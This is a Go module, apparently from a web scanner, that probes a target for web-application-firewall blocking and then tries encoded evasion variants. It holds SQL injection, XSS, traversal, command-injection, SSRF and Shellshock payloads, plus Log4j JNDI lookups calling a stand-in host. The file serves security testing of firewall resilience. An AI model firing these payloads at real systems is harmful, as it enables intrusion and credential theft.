package bypass

import (
	"context"
	"crypto/md5"
	"fmt"
	"strings"
	"time"

	"github.com/darkcipher/silhouette/pkg/httpclient"
	"github.com/darkcipher/silhouette/pkg/scanner"
)

type Engine struct {
	client  *httpclient.Client
	target  string
	verbose bool
}

type bypassVariant struct {
	Name        string
	Category    string
	Description string
	Transform   func(blocked blockedPayload) testCase
}

type blockedPayload struct {
	Name       string
	Category   string
	Payload    string
	IsHeader   bool
	HeaderKey  string
	HeaderVal  string
	StatusCode int
	BodyHash   [16]byte
}

type testCase struct {
	URL     string
	Method  string
	Headers map[string]string
	Body    string
}

var headerBypasses = []struct {
	Name    string
	Header  string
	Value   string
	Desc    string
}{
	{"X-Originating-IP", "X-Originating-IP", "127.0.0.1", "Spoof origin via X-Originating-IP"},
	{"X-Forwarded-For Localhost", "X-Forwarded-For", "127.0.0.1", "Inject localhost via XFF"},
	{"X-Remote-IP", "X-Remote-IP", "127.0.0.1", "Override remote IP detection"},
	{"X-Remote-Addr", "X-Remote-Addr", "127.0.0.1", "Override remote address"},
	{"X-Real-IP", "X-Real-IP", "127.0.0.1", "Trusted proxy IP header"},
	{"X-Custom-IP-Authorization", "X-Custom-IP-Authorization", "127.0.0.1", "Custom IP auth bypass"},
	{"X-Original-URL", "X-Original-URL", "/", "URL rewrite bypass"},
	{"X-Rewrite-URL", "X-Rewrite-URL", "/", "URL rewrite bypass (IIS)"},
	{"X-HTTP-Method-Override POST", "X-HTTP-Method-Override", "POST", "Method override to POST"},
	{"X-HTTP-Method PUT", "X-HTTP-Method", "PUT", "Method override to PUT"},
}

func New(client *httpclient.Client, target string, verbose bool) *Engine {
	return &Engine{client: client, target: target, verbose: verbose}
}

func (e *Engine) Analyze(ctx context.Context) scanner.ModuleResult {
	start := time.Now()
	result := scanner.ModuleResult{Module: "bypass"}

	baseline, err := e.client.Get(ctx, e.target, nil)
	if err != nil {
		result.Error = fmt.Sprintf("baseline request failed: %v", err)
		result.Duration = time.Since(start).Seconds()
		return result
	}
	baselineHash := md5.Sum(baseline.Body)

	blocked := e.findBlockedPayloads(ctx, baselineHash)

	if len(blocked) == 0 {
		result.Findings = append(result.Findings, scanner.Finding{
			Category:   "bypass",
			Name:       "No Blocked Payloads to Bypass",
			Confidence: scanner.ConfCertain,
			Details:    "WAF did not block any test payloads — bypass testing requires at least one blocked payload as a reference",
		})

		headerFindings := e.testHeaderBypasses(ctx, baseline)
		result.Findings = append(result.Findings, headerFindings...)

		result.Duration = time.Since(start).Seconds()
		return result
	}

	result.Findings = append(result.Findings, scanner.Finding{
		Category:   "bypass_baseline",
		Name:       "Blocked Payloads (Bypass Targets)",
		Value:      fmt.Sprintf("%d payloads blocked by WAF", len(blocked)),
		Confidence: scanner.ConfCertain,
		Evidence:   blockedNames(blocked),
	})

	var totalBypassed, totalTested int

	for _, bp := range blocked {
		variants := generateVariants(bp, e.target)

		for _, v := range variants {
			select {
			case <-ctx.Done():
				result.Duration = time.Since(start).Seconds()
				return result
			default:
			}

			totalTested++
			bypassed := e.testVariant(ctx, v, bp)

			if bypassed {
				totalBypassed++
				result.Findings = append(result.Findings, scanner.Finding{
					Category:   "bypass_confirmed",
					Name:       fmt.Sprintf("%s → %s", bp.Name, v.Name),
					Value:      "BYPASS CONFIRMED",
					Confidence: scanner.ConfCertain,
					Details:    fmt.Sprintf("Original '%s' was blocked (HTTP %d), but variant '%s' got through", bp.Name, bp.StatusCode, v.Name),
					Evidence:   []string{v.Description},
				})
			}
		}
	}

	headerFindings := e.testHeaderBypasses(ctx, baseline)
	result.Findings = append(result.Findings, headerFindings...)

	if totalBypassed > 0 {
		rate := float64(totalBypassed) / float64(totalTested) * 100
		resilience := "High"
		if rate > 40 {
			resilience = "Low"
		} else if rate > 15 {
			resilience = "Medium"
		}
		result.Findings = append(result.Findings, scanner.Finding{
			Category:   "bypass_assessment",
			Name:       "WAF Bypass Resilience",
			Value:      resilience,
			Confidence: scanner.ConfCertain,
			Details:    fmt.Sprintf("%d/%d bypass variants succeeded (%.0f%%)", totalBypassed, totalTested, rate),
		})
	} else {
		result.Findings = append(result.Findings, scanner.Finding{
			Category:   "bypass_assessment",
			Name:       "WAF Bypass Resilience",
			Value:      "High",
			Confidence: scanner.ConfHigh,
			Details:    fmt.Sprintf("0/%d bypass variants succeeded — WAF rules are robust", totalTested),
		})
	}

	result.Findings = append(result.Findings, scanner.Finding{
		Category:   "bypass_summary",
		Name:       "Bypass Test Summary",
		Value:      fmt.Sprintf("%d confirmed bypasses out of %d tests", totalBypassed, totalTested),
		Confidence: scanner.ConfCertain,
	})

	result.Duration = time.Since(start).Seconds()
	return result
}

func (e *Engine) findBlockedPayloads(ctx context.Context, baselineHash [16]byte) []blockedPayload {
	payloads := []struct {
		Name     string
		Category string
		Param    string
		Header   string
		HdrVal   string
	}{
		{"SQLi Basic", "sqli", "id=1'+OR+'1'='1", "", ""},
		{"SQLi UNION", "sqli", "id=1+UNION+SELECT+null,null,null--", "", ""},
		{"XSS Script", "xss", "q=<script>alert(1)</script>", "", ""},
		{"XSS Event", "xss", "q=<img+src=x+onerror=alert(1)>", "", ""},
		{"Path Traversal", "lfi", "file=../../../../etc/passwd", "", ""},
		{"Command Injection", "rce", "cmd=;cat+/etc/passwd", "", ""},
		{"XXE Probe", "xxe", "data=<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>", "", ""},
		{"SSRF Probe", "ssrf", "url=http://169.254.169.254/latest/meta-data/", "", ""},
		{"Log4j JNDI", "log4j", "", "X-Api-Version", "${jndi:ldap://test.example.com/exploit}"},
		{"ShellShock", "rce", "", "User-Agent", "() { :; }; echo vulnerable"},
	}

	var blocked []blockedPayload

	for _, p := range payloads {
		select {
		case <-ctx.Done():
			return blocked
		default:
		}

		var resp *httpclient.Response
		var err error

		if p.Header != "" {
			headers := map[string]string{p.Header: p.HdrVal}
			resp, err = e.client.Get(ctx, e.target, headers)
		} else {
			sep := "?"
			if strings.Contains(e.target, "?") {
				sep = "&"
			}
			resp, err = e.client.Get(ctx, e.target+sep+p.Param, nil)
		}

		if err != nil {
			continue
		}

		bodyHash := md5.Sum(resp.Body)
		isBlocked := false

		if resp.StatusCode == 403 || resp.StatusCode == 406 || resp.StatusCode == 429 || resp.StatusCode == 503 {
			bodyStr := strings.ToLower(string(resp.Body))
			blockIndicators := []string{"blocked", "denied", "forbidden", "firewall", "waf", "security", "not acceptable"}
			hits := 0
			for _, ind := range blockIndicators {
				if strings.Contains(bodyStr, ind) {
					hits++
				}
			}
			if resp.StatusCode == 403 || hits >= 1 {
				isBlocked = true
			}
		}

		if isBlocked && bodyHash != baselineHash {
			bp := blockedPayload{
				Name:       p.Name,
				Category:   p.Category,
				StatusCode: resp.StatusCode,
				BodyHash:   bodyHash,
			}
			if p.Header != "" {
				bp.IsHeader = true
				bp.HeaderKey = p.Header
				bp.HeaderVal = p.HdrVal
			} else {
				bp.Payload = p.Param
			}
			blocked = append(blocked, bp)
		}
	}

	return blocked
}

func generateVariants(bp blockedPayload, target string) []bypassVariant {
	var variants []bypassVariant

	if bp.IsHeader {
		return variants
	}

	switch bp.Category {
	case "sqli":
		variants = append(variants,
			bypassVariant{Name: "Double URL Encode", Category: "encoding",
				Description: "Double-encode special characters to bypass single-decode filters",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?" + doubleEncode(bp.Payload), Method: "GET"}
				}},
			bypassVariant{Name: "Mixed Case", Category: "case",
				Description: "Alternating case evades case-sensitive pattern matching",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?" + mixCase(bp.Payload), Method: "GET"}
				}},
			bypassVariant{Name: "Inline Comment", Category: "comment",
				Description: "SQL inline comments break keyword matching",
				Transform: func(bp blockedPayload) testCase {
					p := strings.ReplaceAll(bp.Payload, "UNION", "UN/**/ION")
					p = strings.ReplaceAll(p, "SELECT", "SEL/**/ECT")
					p = strings.ReplaceAll(p, "OR", "O/**/R")
					return testCase{URL: target + "?" + p, Method: "GET"}
				}},
			bypassVariant{Name: "Tab Instead of Space", Category: "whitespace",
				Description: "Replace spaces with tabs to bypass tokenization",
				Transform: func(bp blockedPayload) testCase {
					p := strings.ReplaceAll(bp.Payload, "+", "%09")
					return testCase{URL: target + "?" + p, Method: "GET"}
				}},
			bypassVariant{Name: "Newline Instead of Space", Category: "whitespace",
				Description: "Newline characters as whitespace substitute",
				Transform: func(bp blockedPayload) testCase {
					p := strings.ReplaceAll(bp.Payload, "+", "%0a")
					return testCase{URL: target + "?" + p, Method: "GET"}
				}},
			bypassVariant{Name: "Hex Encoded Keywords", Category: "encoding",
				Description: "Hex-encode SQL keywords to bypass pattern matching",
				Transform: func(bp blockedPayload) testCase {
					p := strings.ReplaceAll(bp.Payload, "UNION", "%55%4e%49%4f%4e")
					p = strings.ReplaceAll(p, "SELECT", "%53%45%4c%45%43%54")
					return testCase{URL: target + "?" + p, Method: "GET"}
				}},
			bypassVariant{Name: "MySQL Version Comment", Category: "comment",
				Description: "MySQL version-conditional comments execute on MySQL but look like comments",
				Transform: func(bp blockedPayload) testCase {
					p := strings.ReplaceAll(bp.Payload, "UNION", "/*!50000UNION*/")
					p = strings.ReplaceAll(p, "SELECT", "/*!50000SELECT*/")
					return testCase{URL: target + "?" + p, Method: "GET"}
				}},
		)
	case "xss":
		variants = append(variants,
			bypassVariant{Name: "Mixed Case Tags", Category: "case",
				Description: "Mixed case HTML tags bypass lowercase-only filters",
				Transform: func(bp blockedPayload) testCase {
					p := strings.ReplaceAll(bp.Payload, "script", "ScRiPt")
					p = strings.ReplaceAll(p, "onerror", "OnErRoR")
					return testCase{URL: target + "?" + p, Method: "GET"}
				}},
			bypassVariant{Name: "SVG Payload", Category: "tag_bypass",
				Description: "SVG onload event bypasses script tag filters",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?q=<svg/onload=alert(1)>", Method: "GET"}
				}},
			bypassVariant{Name: "Details Tag", Category: "tag_bypass",
				Description: "HTML5 details element ontoggle event",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?q=<details+open+ontoggle=alert(1)>", Method: "GET"}
				}},
			bypassVariant{Name: "Template Literal", Category: "encoding",
				Description: "JavaScript template literals bypass quote filters",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?q=<script>alert`1`</script>", Method: "GET"}
				}},
			bypassVariant{Name: "Double Encode", Category: "encoding",
				Description: "Double URL encode angle brackets",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?q=%253Cscript%253Ealert(1)%253C/script%253E", Method: "GET"}
				}},
			bypassVariant{Name: "HTML Entity", Category: "encoding",
				Description: "HTML entity encoded payload",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?q=%26%23x3C%3Bscript%26%23x3E%3Balert(1)%26%23x3C%3B/script%26%23x3E%3B", Method: "GET"}
				}},
		)
	case "lfi":
		variants = append(variants,
			bypassVariant{Name: "Double Encode Path", Category: "encoding",
				Description: "Double-encode path traversal sequences",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?file=..%252f..%252f..%252f..%252fetc/passwd", Method: "GET"}
				}},
			bypassVariant{Name: "Null Byte", Category: "null_byte",
				Description: "Null byte truncation to bypass extension checks",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?file=../../../../etc/passwd%00.jpg", Method: "GET"}
				}},
			bypassVariant{Name: "UTF-8 Encoding", Category: "encoding",
				Description: "UTF-8 overlong encoding for path traversal",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?file=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", Method: "GET"}
				}},
		)
	case "rce":
		variants = append(variants,
			bypassVariant{Name: "Newline Injection", Category: "encoding",
				Description: "Newline character before command",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?cmd=%0acat+/etc/passwd", Method: "GET"}
				}},
			bypassVariant{Name: "Backtick Substitution", Category: "encoding",
				Description: "Backtick command substitution",
				Transform: func(bp blockedPayload) testCase {
					return testCase{URL: target + "?cmd=`cat+/etc/passwd`", Method: "GET"}
				}},
		)
	case "log4j":
		variants = append(variants,
			bypassVariant{Name: "Log4j Nested", Category: "encoding",
				Description: "Nested JNDI lookup to bypass keyword filters",
				Transform: func(bp blockedPayload) testCase {
					return testCase{
						URL:     target,
						Method:  "GET",
						Headers: map[string]string{"X-Api-Version": "${${lower:j}ndi:${lower:l}dap://test.example.com/exploit}"},
					}
				}},
			bypassVariant{Name: "Log4j Unicode", Category: "encoding",
				Description: "Unicode-escaped JNDI to bypass pattern match",
				Transform: func(bp blockedPayload) testCase {
					return testCase{
						URL:     target,
						Method:  "GET",
						Headers: map[string]string{"X-Api-Version": "${j${::-n}d${::-i}:ldap://test.example.com/exploit}"},
					}
				}},
		)
	}

	return variants
}

func (e *Engine) testVariant(ctx context.Context, v bypassVariant, bp blockedPayload) bool {
	tc := v.Transform(bp)

	method := tc.Method
	if method == "" {
		method = "GET"
	}

	resp, err := e.client.Do(ctx, method, tc.URL, tc.Headers, tc.Body)
	if err != nil {
		return false
	}

	if resp.StatusCode == bp.StatusCode {
		respHash := md5.Sum(resp.Body)
		if respHash == bp.BodyHash {
			return false
		}
	}

	if resp.StatusCode == 403 || resp.StatusCode == 406 || resp.StatusCode == 429 {
		return false
	}

	bodyStr := strings.ToLower(string(resp.Body))
	blockIndicators := []string{"blocked", "denied", "forbidden", "firewall", "waf", "security violation", "access denied"}
	hits := 0
	for _, ind := range blockIndicators {
		if strings.Contains(bodyStr, ind) {
			hits++
		}
	}
	if hits >= 2 {
		return false
	}

	if bp.StatusCode == 403 && (resp.StatusCode == 200 || resp.StatusCode == 301 || resp.StatusCode == 302) {
		return true
	}

	respHash := md5.Sum(resp.Body)
	if respHash != bp.BodyHash && resp.StatusCode != bp.StatusCode && resp.StatusCode < 400 {
		return true
	}

	return false
}

func (e *Engine) testHeaderBypasses(ctx context.Context, baseline *httpclient.Response) []scanner.Finding {
	var findings []scanner.Finding
	baseHash := md5.Sum(baseline.Body)

	for _, hb := range headerBypasses {
		select {
		case <-ctx.Done():
			return findings
		default:
		}

		headers := map[string]string{hb.Header: hb.Value}
		resp, err := e.client.Get(ctx, e.target, headers)
		if err != nil {
			continue
		}

		respHash := md5.Sum(resp.Body)

		if resp.StatusCode != baseline.StatusCode && resp.StatusCode < 400 && respHash != baseHash {
			findings = append(findings, scanner.Finding{
				Category:   "bypass_header",
				Name:       hb.Name,
				Value:      "Behavior Changed",
				Confidence: scanner.ConfHigh,
				Details:    hb.Desc,
				Evidence: []string{
					fmt.Sprintf("Header: %s: %s", hb.Header, hb.Value),
					fmt.Sprintf("Baseline: HTTP %d → With header: HTTP %d", baseline.StatusCode, resp.StatusCode),
				},
			})
		}
	}

	if len(findings) == 0 {
		findings = append(findings, scanner.Finding{
			Category:   "bypass_header",
			Name:       "Header-Based Bypasses",
			Value:      "None Effective",
			Confidence: scanner.ConfHigh,
			Details:    fmt.Sprintf("Tested %d header bypass techniques — target is not affected", len(headerBypasses)),
		})
	}

	return findings
}

func doubleEncode(s string) string {
	s = strings.ReplaceAll(s, "'", "%2527")
	s = strings.ReplaceAll(s, " ", "%2520")
	s = strings.ReplaceAll(s, "=", "%253D")
	return s
}

func mixCase(s string) string {
	keywords := []string{"UNION", "SELECT", "OR", "AND", "FROM", "WHERE"}
	for _, kw := range keywords {
		mixed := ""
		for i, c := range kw {
			if i%2 == 0 {
				mixed += strings.ToUpper(string(c))
			} else {
				mixed += strings.ToLower(string(c))
			}
		}
		s = strings.ReplaceAll(s, kw, mixed)
	}
	return s
}

func blockedNames(blocked []blockedPayload) []string {
	names := make([]string, len(blocked))
	for i, b := range blocked {
		names[i] = fmt.Sprintf("%s (HTTP %d)", b.Name, b.StatusCode)
	}
	return names
}
